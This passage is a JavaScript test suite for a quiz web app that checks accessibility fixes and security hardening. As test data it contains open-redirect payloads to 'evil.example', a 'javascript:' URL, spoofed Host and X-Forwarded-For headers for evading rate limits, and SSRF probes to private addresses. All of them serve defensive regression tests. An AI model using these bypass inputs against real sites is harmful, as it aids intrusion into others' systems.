    const missing = inputs.filter(id => !new RegExp('<input id="' + id + '"[^>]*\\brequired\\b[^>]*aria-describedby="errorMsg"').test(body));
    ok(missing.length === 0, 'join inputs are required + described by #errorMsg', 'missing: ' + missing.join(', '));
    ok(/<button class="btn" id="joinBtn" type="submit">/.test(body), 'Join button is type="submit"');
    ok(/getElementById\('joinForm'\)\.addEventListener\('submit'/.test(body), 'submit listener is bound on the form (not a click handler on the button)');
    ok(!/classList\.remove\('active'\), 4000\)/.test(body), 'join error no longer auto-hides after 4 s');
    ok(/setAttribute\('aria-invalid', 'true'\)/.test(body) && /bad\[0\]\.focus\(\)/.test(body), 'validation marks fields aria-invalid and moves focus to the first one');
    // Answer buttons: state in the name, aria-pressed, real disabled for 50/50.
    ok(/removed by 50\/50/.test(body) && /'your answer'/.test(body) && /'correct, your answer'/.test(body), 'answer state is appended to the accessible name');
    ok(/setAttribute\('aria-pressed'/.test(body), 'selection is exposed via aria-pressed');
    ok(/if \(eliminated\) btn\.disabled = true;/.test(body), '50/50-removed options are disabled (keyboard cannot activate them)');
    ok(!/\.answer-btn\.eliminated\{[^}]*pointer-events:none/.test(body), 'eliminated CSS no longer relies on pointer-events:none alone');
    ok(/class="state-tag"/.test(body) && /✓ Correct/.test(body) && /✗ Your answer/.test(body), 'visible ✓ / ✗ state tag is rendered (state is not colour-only)');
    // Contrast: white text on the top colour of each state gradient must be ≥ 4.5:1.
    const fills = {
      '.answer-btn.selected': /\.answer-btn\.selected\{background:linear-gradient\(180deg,(#[0-9a-f]{6})/,
      '.answer-btn.correct':  /\.answer-btn\.correct\{background:linear-gradient\(180deg,(#[0-9a-f]{6})/,
      '.answer-btn.wrong':    /\.answer-btn\.wrong\{background:linear-gradient\(180deg,(#[0-9a-f]{6})/,
      '.answer-btn.pending':  /\.answer-btn\.pending\{[^}]*background:linear-gradient\(180deg,(#[0-9a-f]{6})/,
      '.lock-in-btn':         /\.lock-in-btn\{[^}]*background:linear-gradient\(180deg,(#[0-9a-f]{6})/,
    };
    for (const [sel, re] of Object.entries(fills)) {
      const m = body.match(re);
      const ratio = m ? contrastRatio('#ffffff', m[1]) : 0;
      ok(ratio >= 4.5, `${sel} fill gives white text ≥ 4.5:1 (${m ? m[1] + ' → ' + ratio.toFixed(2) + ':1' : 'rule not found'})`);
    }
    ok(/\.answer-btn\.selected \.letter,\.answer-btn\.correct \.letter,\.answer-btn\.wrong \.letter\{color:#fff\}/.test(body), 'answer letter turns white in selected / correct / wrong states (gold failed on those fills)');
  }

  section('A11Y: admin page — ARIA tabs, live-region banners');
  {
    const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const r = await request('GET', '/admin', { headers: { Cookie: cookie } });
    const body = r.body;
    ok(r.status === 200, 'GET /admin (signed in) returns 200');
    ok(/<div class="tabs" role="tablist" aria-label="[^"]+" id="adminTabs">/.test(body), 'tab strip is a labelled role="tablist"');
    const tabs = body.match(/<button type="button" class="tab[^"]*" role="tab"[^>]*>/g) || [];
    ok(tabs.length === 7, 'seven <button role="tab"> tabs (Overview, Players, Sessions, Questions, Branding, Settings, Event Log)', 'found ' + tabs.length);
    ok(!/<div class="tab\b/.test(body), 'no <div class="tab"> remains');
    const selected = tabs.filter(t => /aria-selected="true"/.test(t));
    ok(selected.length === 1 && !/tabindex="-1"/.test(selected[0]) && tabs.filter(t => /tabindex="-1"/.test(t)).length === tabs.length - 1,
       'roving tabindex: exactly one tab is selected and in the Tab order');
    const broken = tabs.filter(t => {
      const id = (t.match(/ id="(tab-[a-z]+)"/) || [])[1];
      const panel = (t.match(/aria-controls="(panel-[a-z]+)"/) || [])[1];
      return !id || !panel || !new RegExp('role="tabpanel" id="' + panel + '" aria-labelledby="' + id + '"').test(body);
    });
    ok(broken.length === 0, 'every tab controls a role="tabpanel" that is labelled by it', broken.join('\n'));
    ok(/e\.key === 'ArrowRight'/.test(body) && /e\.key === 'ArrowLeft'/.test(body) && /e\.key === 'Home'/.test(body) && /e\.key === 'End'/.test(body), 'tablist handles Left / Right / Home / End keys');
    ok(/setAttribute\('aria-selected', on \? 'true' : 'false'\)/.test(body), 'switchTab() keeps aria-selected in sync');
    ok(/getElementById\('panel-branding'\)\.addEventListener\('tab:shown'/.test(body) && !/\.tab\[data-tab="branding"\]'\)\.addEventListener\('click'/.test(body),
       'Branding lazy-load fires on tab:shown (any input method), not on click only');
    ok(/<button type="button" class="btn small ghost" data-switch-tab="log"/.test(body) && !/<a class="btn small ghost" data-switch-tab/.test(body), '"View all" is a <button>, not an href-less <a>');
    ok(/<div id="banner-area" role="status" aria-live="polite">/.test(body), '#banner-area is a polite live region');
    ok(!/lastBannerTimeout|area\.innerHTML = '', 5000|animation:fadeOut|@keyframes fadeOut/.test(body), 'success banners no longer auto-dismiss (no 5 s timer, no CSS fade-out)');
  }

  section('A11Y: host page — correct-answer contrast');
  {
    const h = await loginAs('host', process.env.HOST_TOKEN);
    const r = await request('GET', '/host', { headers: { Cookie: h.cookie } });
    const body = r.body;
    ok(r.status === 200, 'GET /host (signed in) returns 200');
    const m = body.match(/\.answer\.correct\{background:linear-gradient\(180deg,(#[0-9a-f]{6})/);
    const ratio = m ? contrastRatio('#ffffff', m[1]) : 0;
    ok(ratio >= 4.5, `.answer.correct fill gives white text ≥ 4.5:1 (${m ? m[1] + ' → ' + ratio.toFixed(2) + ':1' : 'rule not found'})`);
    ok(/\.answer\.correct \.letter\{color:#fff\}/.test(body) && /\.answer\.correct\{[^}]*color:#fff/.test(body), 'correct-answer letter and text are white (gold on green was 2.0:1)');
  }

  section('A11Y: every page — zoomable viewport, no inline event-handler attributes (CSP nonce cannot cover them)');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const pages = [['/', {}], ['/admin', { Cookie: admin.cookie }], ['/host', { Cookie: host.cookie }], ['/present', { Cookie: host.cookie }]];
    for (const [p, headers] of pages) {
      const r = await request('GET', p, { headers });
      const hits = r.body.match(/<[a-z][^>]*\son[a-z]+\s*=/gi) || [];
      ok(hits.length === 0, `${p}: no on*= attributes in the markup`, hits.slice(0, 3).join('\n'));
      ok(!/user-scalable\s*=\s*no/i.test(r.body), `${p}: viewport allows zoom`);
    }
  }
}

async function v111SecurityFixTests() {
  // -- F1: parseCookies must not crash on malformed `%` sequences.
  section('F1: malformed cookie does not crash the server (URIError swallowed)');
  // Direct parseCookies smoke first — was throwing URIError pre-fix.
  let threw = null;
  try { parseCookies('omegaquiz_sess=%X'); } catch (e) { threw = e; }
  ok(threw === null, 'parseCookies tolerates malformed % encoding');
  threw = null;
  try { parseCookies('omegaquiz_sess=%'); } catch (e) { threw = e; }
  ok(threw === null, 'parseCookies tolerates a trailing %');
  // End-to-end via WS upgrade — pre-fix this triggered uncaughtException →
  // gracefulShutdown. Now we expect a normal connection that ignores the bad
  // cookie (ws.role === null).
  const ws = await openWs({ cookie: 'omegaquiz_sess=%X' });
  ws.send(JSON.stringify({ type: 'admin:hello' }));
  // We should get an "error: Not signed in" rather than a torn-down server.
  const m = await waitMessage(ws, x => x && x.type === 'error', 2000).catch(() => null);
  ok(m !== null, 'WS upgrade survives a malformed session cookie');
  try { ws.close(); } catch {}
  // And the HTTP path no longer leaks Express's default stack page.
  const httpRes = await request('GET', '/host', { headers: { Cookie: 'omegaquiz_sess=%X' } });
  ok(httpRes.status === 302 || httpRes.status === 500, 'HTTP auth-required path responds (302 redirect OR 500)');
  ok(!/URIError|at parseCookies|at sessionFromReq/.test(httpRes.body || ''), 'response body does not leak a JS stack');

  // -- F2: login rate-limit window guard.
  section('F2: login rate-limit blocks after 5 failures (was broken pre-fix)');
  const ip = '198.51.100.42'; // RFC 5737 documentation address
  clearLoginFailures(ip);
  ok(!isBlocked(ip), 'fresh IP starts unblocked');
  for (let i = 0; i < LOGIN_FAILURE_MAX - 1; i++) recordLoginFailure(ip);
  ok(!isBlocked(ip), `${LOGIN_FAILURE_MAX - 1} failures stays below threshold`);
  recordLoginFailure(ip);
  ok(isBlocked(ip), `${LOGIN_FAILURE_MAX} failures triggers block`);
  // Counter must NOT reset on the next failure (this is the bug we fixed).
  recordLoginFailure(ip);
  ok(isBlocked(ip), 'block persists across subsequent failures (counter not reset)');
  clearLoginFailures(ip);
  ok(!isBlocked(ip), 'clearLoginFailures unblocks');
  // End-to-end through POST /auth/login (uses 127.0.0.1 which TRUST_PROXY=auto
  // treats as a reverse-proxy peer — so we'll spoof XFF to use the test IP
  // and avoid stomping other tests' rate-limit bucket).
  clearLoginFailures(ip);
  let blockedAt = null;
  for (let i = 1; i <= LOGIN_FAILURE_MAX + 1; i++) {
    const r = await request('POST', '/auth/login', {
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'X-Forwarded-For': ip
      },
      body: 'role=admin&token=wrong' + i + '&next=' + encodeURIComponent('/admin')
    });
    if (r.status === 429) { blockedAt = i; break; }
  }
  ok(blockedAt !== null && blockedAt <= LOGIN_FAILURE_MAX + 1, `live POST blocked by attempt ${blockedAt}`);
  clearLoginFailures(ip);

  // -- F4: tightened `next` regex rejects scheme-relative URLs.
  section('F4: /auth/login?next= rejects scheme-relative open-redirect targets');
  ok(isSafeNext('/admin') === true, 'isSafeNext accepts /admin');
  ok(isSafeNext('/host?ref=qr') === true, 'isSafeNext accepts a benign path with query');
  ok(isSafeNext('//evil.example/path') === false, 'isSafeNext rejects // scheme-relative');
  ok(isSafeNext('/\\evil.example') === false, 'isSafeNext rejects /\\ Windows UNC shape');
  ok(isSafeNext('http://evil.example/x') === false, 'isSafeNext rejects http:// absolute');
  ok(isSafeNext('javascript:alert(1)') === false, 'isSafeNext rejects javascript:');
  ok(isSafeNext('') === false, 'isSafeNext rejects empty');
  ok(isSafeNext('a'.repeat(513)) === false, 'isSafeNext rejects oversized values');
  // GET reflection: the form field for an open-redirect next is sanitized to /<role>.
  const loginPage = await request('GET', '/auth/login?role=admin&next=' + encodeURIComponent('//evil.example/path'));
  ok(loginPage.status === 200, 'GET /auth/login returns 200');
  ok(!/value="\/\/evil\.example/.test(loginPage.body), 'form does NOT reflect //evil.example');
  ok(/name="next" value="\/admin"/.test(loginPage.body), 'form falls back to /admin');
  // POST: a valid token + malicious next should redirect to /admin, not //evil.example.
  clearLoginFailures(ip);
  const goodPost = await request('POST', '/auth/login', {
    headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'X-Forwarded-For': ip },
    body: 'role=admin&token=' + encodeURIComponent(process.env.ADMIN_TOKEN) + '&next=' + encodeURIComponent('//evil.example/owned')
  });
  ok(goodPost.status === 302, 'valid login returns 302');
  ok(goodPost.headers.location === '/admin', `Location is /admin (got "${goodPost.headers.location}")`);
  clearLoginFailures(ip);

  // -- F5: lifeline:askit only reaches authenticated WS roles.
  section('F5: lifeline:askit does not leak to unauthenticated WS clients');
  // Reset to known-good state and prepare an admin who will fire askit.
  const adminLogin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const adminWs = await openWs({ cookie: adminLogin.cookie });
  adminWs.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(adminWs, m => m.type === 'admin:init');
  // Drain the post-hello admin:state push so it doesn't shadow later waits.
  await waitMessage(adminWs, m => m.type === 'admin:state').catch(() => null);
  // Reset and seed a fresh game with one player.
  adminWs.send(JSON.stringify({
    type: 'admin:action',
    action: 'game:host-action',
    payload: { hostAction: 'reset-game' }
  }));
  await new Promise(r => setTimeout(r, 60));
  // Pull the current join code from a fresh state push.
  let joinCode = null;
  adminWs.send(JSON.stringify({ type: 'admin:hello' }));
  const initAgain = await waitMessage(adminWs, m => m.type === 'admin:state');
  joinCode = initAgain.state.joinCode;
  // Open one player + one unauthenticated eavesdropper.
  const player = await openWs();
  clearJoinFailures('127.0.0.1');
  player.send(JSON.stringify({ type: 'player:join', name: 'F5P', email: 'f5@example.test', joinCode }));
  await waitMessage(player, m => m.type === 'player:joined');
  const eavesdropper = await openWs();
  // Track every message the eavesdropper receives.
  const evilMsgs = [];
  eavesdropper.on('message', raw => { try { evilMsgs.push(JSON.parse(raw)); } catch {} });
  // Start the game + fire askit.
  adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'start-game' } }));
  await new Promise(r => setTimeout(r, 60));
  adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'apply-lifeline', hostPayload: { type: 'askit' } } }));
  // The board and admin get askit; players no longer do (the phones never
  // showed it, and the correct letter was readable in any player's dev tools).
  const playerAskit = waitMessage(player, m => m.type === 'lifeline:askit', 1500).catch(() => null);
  const adminSawAskit = await waitMessage(adminWs, m => m.type === 'lifeline:askit', 1500).catch(() => null);
  ok(adminSawAskit !== null && typeof adminSawAskit.correctLetter === 'string', 'admin receives lifeline:askit');
  ok((await playerAskit) === null, 'player does NOT receive lifeline:askit (correct letter stays off the phones)');
  await new Promise(r => setTimeout(r, 250)); // give time for any stray broadcast
  const evilSawAskit = evilMsgs.some(m => m && m.type === 'lifeline:askit');
  ok(!evilSawAskit, 'unauthenticated WS did NOT receive lifeline:askit');
  try { adminWs.close(); player.close(); eavesdropper.close(); } catch {}
  // Reset state so we don't leak into later tests.
  const reset = await loginAs('admin', process.env.ADMIN_TOKEN);
  const reAdmin = await openWs({ cookie: reset.cookie });
  reAdmin.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(reAdmin, m => m.type === 'admin:init');
  reAdmin.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'reset-game' } }));
  await new Promise(r => setTimeout(r, 60));
  try { reAdmin.close(); } catch {}

  // -- F6: SSRF redirect re-validation.
  section('F6: fetchTextSafe re-validates every redirect hop');
  // Monkey-patch globalThis.fetch to simulate a 302 from a public host to
  // either a private IP or http://. Restore the original at the end so other
  // tests are unaffected.
  const realFetch = globalThis.fetch;
  function fakeRespond(status, headers, body = '') {
    const headerMap = new Map(Object.entries(headers).map(([k, v]) => [k.toLowerCase(), v]));
    return {
      ok: status >= 200 && status < 300,
      status,
      type: 'basic',
      headers: { get: k => headerMap.get(String(k).toLowerCase()) || null },
      body: {
        getReader() {
          let sent = false;
          return {
            async read() {
              if (sent) return { done: true };
              sent = true;
              return { value: new TextEncoder().encode(body), done: false };
            }
          };
        }
      }
    };
  }
  const fakeFetchSeqs = {
    'https://safe.example/manifest.json': [{ status: 302, headers: { location: 'http://safe.example/manifest.json' } }],
    'https://safe.example/private-redirect': [{ status: 302, headers: { location: 'https://10.0.0.5/secret' } }],
    'https://safe.example/loop': Array.from({ length: 10 }, () => ({ status: 302, headers: { location: 'https://safe.example/loop' } })),
    'https://safe.example/no-location': [{ status: 302, headers: {} }],
    'https://safe.example/ok': [{ status: 200, headers: { 'content-type': 'application/json' }, body: '{"ok":true}' }]
  };
  globalThis.fetch = async (urlStr /* , opts */) => {
    const seq = fakeFetchSeqs[urlStr];
    if (!seq) throw new Error('unexpected fetch URL in test: ' + urlStr);
    const step = seq.shift() || seq[seq.length - 1] || { status: 500, headers: {} };
    return fakeRespond(step.status, step.headers, step.body);
  };
  try {
    let err = null;
    try { await srv.fetchTextSafe('https://safe.example/manifest.json'); }
    catch (e) { err = e; }
    ok(err && /only https/i.test(err.message), 'redirect to http:// is refused after re-validation');
    err = null;
    try { await srv.fetchTextSafe('https://safe.example/private-redirect'); }
    catch (e) { err = e; }
    ok(err && /loopback|private/i.test(err.message), 'redirect to private IP is refused after re-validation');
    err = null;
    try { await srv.fetchTextSafe('https://safe.example/loop'); }
    catch (e) { err = e; }
    ok(err && /too many redirects/i.test(err.message), 'redirect loop is capped');
    err = null;
    try { await srv.fetchTextSafe('https://safe.example/no-location'); }
    catch (e) { err = e; }
    ok(err && /Location/i.test(err.message), 'redirect without Location header is refused');
    // Happy path: 200 OK passes through unchanged.
    const ok200 = await srv.fetchTextSafe('https://safe.example/ok');
    ok(ok200 && ok200.text === '{"ok":true}', 'non-redirect 200 still works');
  } finally {
    globalThis.fetch = realFetch;
  }

  // -- F7: HTTPS redirect uses a trusted base, not req.headers.host.
  section('F7: production HTTPS redirect uses configured base URL, not Host header');
  // Toggle NODE_ENV for one request. The middleware reads it at request time.
  const prevEnv = process.env.NODE_ENV;
  process.env.NODE_ENV = 'production';
  try {
    // No publicBaseUrl configured yet → expect 400 (not a redirect to Host header).
    const cleared = await request('POST', '/auth/branding-clear', {});  // probe endpoint may not exist — fall through harmlessly.
    cleared; // silence unused warning
    // Use a fresh request with a malicious Host header. We have no real
    // publicBaseUrl set in this test env, so we expect 400.
    const r = await request('GET', '/', { headers: { 'Host': 'evil.example' } });
    if (r.status === 400) {
      ok(true, 'no PUBLIC_BASE_URL → 400 (refuses to redirect to attacker-controlled Host)');
    } else if (r.status === 301) {
      ok(!/evil\.example/.test(String(r.headers.location || '')), 'redirect Location does not contain attacker Host');
    } else {
      ok(false, `unexpected status ${r.status} — expected 400 or 301 with safe Location`);
    }
  } finally {
    process.env.NODE_ENV = prevEnv;
  }

  // -- F3 follow-up (v1.1.2): forwarding headers a client controls must not
  //    mint a fresh rate-limit bucket. The test client connects from
  //    127.0.0.1, which TRUST_PROXY=auto treats as a proxy peer, so the server
  //    reads forwarding headers — exactly the Fly / Render / Railway / Docker
  //    situation. We play the attacker: hold the proxy-appended (rightmost)
  //    X-Forwarded-For entry fixed and rotate everything a client can.
  section('F3 follow-up (v1.1.2): client-supplied proxy headers cannot mint a fresh rate-limit bucket');
  const bucket = '198.51.100.60';
  async function loginAttemptsUntilBlocked(headersFor, key = bucket) {
    clearLoginFailures(key);
    let spoofBlockedAt = null;
    for (let i = 1; i <= LOGIN_FAILURE_MAX + 2; i++) {
      const r = await request('POST', '/auth/login', {
        headers: { 'Content-Type': 'application/x-www-form-urlencoded', ...headersFor(i) },
        body: 'role=admin&token=wrong' + i + '&next=' + encodeURIComponent('/admin')
      });
      if (r.status === 429) { spoofBlockedAt = i; break; }
    }
    clearLoginFailures(key);
    return spoofBlockedAt;
  }
  let spoofBlockedAt = await loginAttemptsUntilBlocked(i => ({ 'X-Forwarded-For': `203.0.113.${i}, ${bucket}` }));
  ok(spoofBlockedAt === LOGIN_FAILURE_MAX + 1, `rotating the leading XFF entry per request still trips the limiter on attempt ${LOGIN_FAILURE_MAX + 1} (blocked at ${spoofBlockedAt})`);
  spoofBlockedAt = await loginAttemptsUntilBlocked(i => ({ 'X-Forwarded-For': `203.0.113.${i}, 203.0.113.${i + 50}, ${bucket}` }));
  ok(spoofBlockedAt === LOGIN_FAILURE_MAX + 1, `two rotating client entries ahead of the proxy entry are still ignored (blocked at ${spoofBlockedAt})`);
  spoofBlockedAt = await loginAttemptsUntilBlocked(i => ({ 'X-Forwarded-For': bucket, 'Fly-Client-IP': `203.0.113.${i}` }));
  ok(spoofBlockedAt === LOGIN_FAILURE_MAX + 1, `rotating Fly-Client-IP is ignored when not running on Fly (blocked at ${spoofBlockedAt})`);
  spoofBlockedAt = await loginAttemptsUntilBlocked(i => ({ 'X-Forwarded-For': bucket, 'CF-Connecting-IP': `203.0.113.${i}` }));
  ok(spoofBlockedAt === LOGIN_FAILURE_MAX + 1, `rotating CF-Connecting-IP is ignored behind a non-Cloudflare peer (blocked at ${spoofBlockedAt})`);
  spoofBlockedAt = await loginAttemptsUntilBlocked(i => ({ 'Fly-Client-IP': `203.0.113.${i}`, 'CF-Connecting-IP': `203.0.113.${i + 50}` }), '127.0.0.1');
  ok(spoofBlockedAt === LOGIN_FAILURE_MAX + 1, `with no XFF the bucket is the socket peer, never a client header (blocked at ${spoofBlockedAt})`);
  for (let i = 1; i <= LOGIN_FAILURE_MAX + 2; i++) { clearLoginFailures(`203.0.113.${i}`); clearLoginFailures(`203.0.113.${i + 50}`); }
  // Control: a genuinely different proxy-appended address IS a different bucket.
  const controlBuckets = [];
  spoofBlockedAt = await loginAttemptsUntilBlocked(i => { controlBuckets.push(`203.0.113.${100 + i}`); return { 'X-Forwarded-For': `6.6.6.6, 203.0.113.${100 + i}` }; });
  controlBuckets.forEach(clearLoginFailures);
  ok(spoofBlockedAt === null, 'control: distinct proxy-appended addresses are distinct buckets (never blocked)');

  // Same rule on the WebSocket path: player:join is keyed on ws.clientIp,
  // resolved once at upgrade time by the same getClientIp.
  const joinBucket = '203.0.113.70';
  ['6.6.6.6', '203.0.113.71', '203.0.113.72', joinBucket].forEach(clearJoinFailures);
  // A fresh connection per attempt: each connection has its own message
  // budget (20), and the limiter under test is keyed on the address.
  const spoofHeaders = { 'X-Forwarded-For': `6.6.6.6, ${joinBucket}`, 'Fly-Client-IP': '203.0.113.71', 'CF-Connecting-IP': '203.0.113.72' };
  let limitedAt = null;
  for (let i = 1; i <= JOIN_FAILURE_MAX + 1; i++) {
    const spoofWs = await openWs({ headers: spoofHeaders });
    spoofWs.send(JSON.stringify({ type: 'player:join', name: 'X', email: 'x@x.test', joinCode: '0000' }));
    const m = await waitMessage(spoofWs, msg => msg.type === 'error');
    try { spoofWs.close(); } catch {}
    if (/too many join attempts/i.test(m.error || '')) { limitedAt = i; break; }
  }
  ok(limitedAt === JOIN_FAILURE_MAX + 1, `WS join: ${JOIN_FAILURE_MAX} wrong codes behind spoofed headers trip the limiter on attempt ${JOIN_FAILURE_MAX + 1} (got ${limitedAt})`);
  ok(isJoinBlocked(joinBucket), 'WS join: the bucket is the proxy-appended XFF entry');
  ok(!isJoinBlocked('6.6.6.6') && !isJoinBlocked('203.0.113.71') && !isJoinBlocked('203.0.113.72'), 'WS join: no client-supplied header value acquired a bucket');
  clearJoinFailures(joinBucket);
}

// ----------------------------------------------------------------------------
// SSRF guard (T1 supplementary): explicit loopback / private-IP refusals on
// fetchTextSafe (the seed-URL fetcher). Code path is the same one that admin
// "Browse sample packs" uses, so this protects both flows.
// ----------------------------------------------------------------------------
async function ssrfGuardTests() {
  section('SSRF guard (T1): loopback + private-IP URLs are refused');
  const { fetchTextSafe } = srv;
  const cases = [
    { url: 'http://example.com/x',         err: /only https/i, label: 'http:// scheme refused' },
    { url: 'ftp://example.com/x',          err: /only https/i, label: 'ftp:// scheme refused' },
    { url: 'https://localhost/x',          err: /private|loopback/i, label: 'localhost refused' },
    { url: 'https://foo.local/x',          err: /private|loopback/i, label: '.local TLD refused' },
    { url: 'https://127.0.0.1/x',          err: /loopback/i, label: '127.0.0.1 refused' },
    { url: 'https://10.0.0.5/x',           err: /loopback|private/i, label: '10/8 refused' },
    { url: 'https://192.168.1.1/x',        err: /loopback|private/i, label: '192.168/16 refused' },
    { url: 'https://172.16.5.5/x',         err: /private/i, label: '172.16/12 refused' },
    { url: 'https://[::1]/x',              err: /ipv6/i, label: 'IPv6 loopback refused' },
    { url: 'not-a-url',                    err: /invalid url/i, label: 'malformed URL refused' }
  ];
  for (const c of cases) {
    let thrown = null;
    try { await fetchTextSafe(c.url); } catch (e) { thrown = e; }
    ok(thrown && c.err.test(thrown.message), c.label + ' (got: ' + (thrown ? thrown.message : 'no error') + ')');
  }
}

// ----------------------------------------------------------------------------
// Keys: re-keying without a restart (CLI remint / links, admin rotate)
// ----------------------------------------------------------------------------
const { spawn, execFile } = require('child_process');
const net = require('net');

function freePort() {
  return new Promise((resolve, reject) => {
    const s = net.createServer();
    s.on('error', reject);
    s.listen(0, '127.0.0.1', () => { const p = s.address().port; s.close(() => resolve(p)); });
  });
}
// Like request() but against an arbitrary port (the spawned child server).
function rawRequest(port, method, urlPath, { headers = {}, body = null } = {}) {
  return new Promise((resolve, reject) => {
    const opts = { hostname: '127.0.0.1', port, method, path: urlPath, headers: { ...headers } };
    if (body != null) opts.headers['Content-Length'] = Buffer.byteLength(body);
    const req = http.request(opts, res => {
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => resolve({
        status: res.statusCode, headers: res.headers,
        body: Buffer.concat(chunks).toString('utf8'), setCookie: res.headers['set-cookie'] || []
      }));
    });
    req.on('error', reject);
    if (body != null) req.write(body);
    req.end();
  });
}
function runCli(args, env) {
  return new Promise(resolve => {
    execFile(process.execPath, [path.join(__dirname, '..', 'server.js'), ...args], { env, timeout: 20000 }, (err, stdout, stderr) => {
      const code = err ? (typeof err.code === 'number' ? err.code : 1) : 0;
      resolve({ code, stdout: String(stdout), stderr: String(stderr) });
    });
  });
}

async function keyRemintTests() {
  const { rotateRecoveryToken, reloadSecretsFromDisk, recoveryTokenSource, keysStatus, importPendingSignInLinks, SIGNIN_LINKS_PATH } = srv;

  section('Keys: parseStartupArgs recognises the remint / links subcommands');
  {
    const a = parseStartupArgs(['node', 'server.js', 'remint', 'admin']);
    ok(a.command === 'remint' && a.commandArgs.length === 1 && a.commandArgs[0] === 'admin', 'remint admin → command + arg');
    const b = parseStartupArgs(['node', 'server.js', 'links']);
    ok(b.command === 'links' && b.commandArgs.length === 0, 'links → command, no args');
    const c = parseStartupArgs(['node', 'server.js', '-u', 'https://example.com/q.json', 'links', 'host']);
    ok(c.command === 'links' && c.commandArgs[0] === 'host' && c.seedUrl === 'https://example.com/q.json', 'flags and a subcommand coexist');
    const d = parseStartupArgs(['node', 'server.js']);
    ok(d.command === null && Array.isArray(d.commandArgs) && d.commandArgs.length === 0, 'no subcommand → command null');
  }

  section('Keys: env-managed tokens (this harness) are reported, never rotated in-process');
  {
    ok(recoveryTokenSource('host') === 'env' && recoveryTokenSource('admin') === 'env', 'source is env when HOST_TOKEN / ADMIN_TOKEN are set');
    const before = srv.HOST_TOKEN;
    const r = rotateRecoveryToken('host', { via: 'test' });
    ok(r.ok === false && r.source === 'env', 'rotation refused for an env-managed token');
    ok(typeof r.suggested === 'string' && r.suggested.startsWith('host-') && r.suggested.length > 40, 'a fresh suggested value is offered instead');
    ok(srv.HOST_TOKEN === before, 'in-memory token unchanged after the refusal');
    const bogus = rotateRecoveryToken('bogus');
    ok(bogus.ok === false && bogus.reason === 'unknown-role', 'unknown role refused');
    ok(Array.isArray(reloadSecretsFromDisk()) && reloadSecretsFromDisk().length === 0, 'reload is a no-op without AUTO_PROVISION_SECRETS');
    const ks = keysStatus();
    ok(ks.host.source === 'env' && ks.admin.source === 'env' && ks.autoProvision === false && ks.secretsPath === null, 'keysStatus reflects the env-managed setup');
    const dump = JSON.stringify(ks);
    ok(!dump.includes(process.env.ADMIN_TOKEN) && !dump.includes(process.env.HOST_TOKEN), 'keysStatus never carries token values');
    const login = await loginAs('host', process.env.HOST_TOKEN);
    ok(login.res.status === 302 && login.res.headers.location === '/host', 'the existing host token still signs in');
  }

  section('Keys: admin WS — keys in admin:init, rotate refused (env), no value leaks');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    const init = await waitMessage(ws, m => m.type === 'admin:init');
    ok(init.keys && init.keys.host && init.keys.admin && init.keys.host.source === 'env', 'admin:init carries keys status');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:keys-status' }));
    const ksMsg = await waitMessage(ws, m => m.type === 'auth:keys-status');
    ok(ksMsg.keys && ksMsg.keys.admin.source === 'env', 'auth:keys-status answers on demand');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'auth:rotate-recovery-token', payload: { role: 'admin' } }));
    const rot = await waitMessage(ws, m => m.type === 'auth:recovery-token');
    ok(rot.ok === false && rot.source === 'env' && rot.role === 'admin', 'rotate refused over WS for an env-managed token');
    ok(!('token' in rot) && rot.keys && rot.keys.admin, 'refusal carries no token but does carry keys status');
    try { ws.close(); } catch {}

    const host = await loginAs('host', process.env.HOST_TOKEN);
    const hws = await openWs({ cookie: host.cookie });
    hws.send(JSON.stringify({ type: 'admin:action', action: 'auth:rotate-recovery-token', payload: { role: 'admin' } }));
    let answered = false;
    try { await waitMessage(hws, m => m.type === 'auth:recovery-token', 500); answered = true; } catch {}
    ok(!answered, 'a host session cannot trigger a rotation');
    try { hws.close(); } catch {}
  }

  section('Keys: pending sign-in links file is imported lazily and honoured by /auth/magic');
  {
    const rnd = () => Math.random().toString(36).slice(2) + Math.random().toString(36).slice(2);
    const good = 'good-' + rnd(), expired = 'expired-' + rnd(), hostLink = 'host-' + rnd();
    fs.writeFileSync(SIGNIN_LINKS_PATH, JSON.stringify([
      { role: 'admin', token: good, expiresAt: Date.now() + 60_000 },
      { role: 'admin', token: expired, expiresAt: Date.now() - 1 },
      { role: 'host', token: hostLink, expiresAt: Date.now() + 60_000 },
      { role: 'superuser', token: 'nope', expiresAt: Date.now() + 60_000 },
      'junk', null
    ]));
    const r1 = await magicPost(good, 'admin');
    ok(r1.status === 302 && r1.headers.location === '/admin', 'file-minted admin link signs in (imported on first press of Sign in)');
    ok((r1.setCookie || []).some(c => c.startsWith('omegaquiz_sess=')), 'session cookie issued');
    ok(!fs.existsSync(SIGNIN_LINKS_PATH), 'links file removed after import');
    const r2 = await magicPost(good, 'admin');
    ok(r2.status === 302 && /error=1/.test(r2.headers.location || ''), 'imported link is single-use');
    const r3 = await magicPost(expired, 'admin');
    ok(r3.status === 302 && /error=1/.test(r3.headers.location || ''), 'expired entry was not imported');
    const g4 = await request('GET', '/auth/magic?t=' + encodeURIComponent(hostLink));
    ok(g4.status === 200 && g4.body.includes('Sign in as host'), 'opening a file-minted host link shows the host Sign in page (import on GET, nothing consumed)');
    const r4 = await magicPost(hostLink, 'host');
    ok(r4.status === 302 && r4.headers.location === '/host', 'host entry imported with the host role');
    // A stale copy of the file must not resurrect a consumed token.
    fs.writeFileSync(SIGNIN_LINKS_PATH, JSON.stringify([{ role: 'admin', token: good, expiresAt: Date.now() + 60_000 }]));
    ok(importPendingSignInLinks() === 0, 're-import of an already-consumed token is ignored');
    const r5 = await magicPost(good, 'admin');
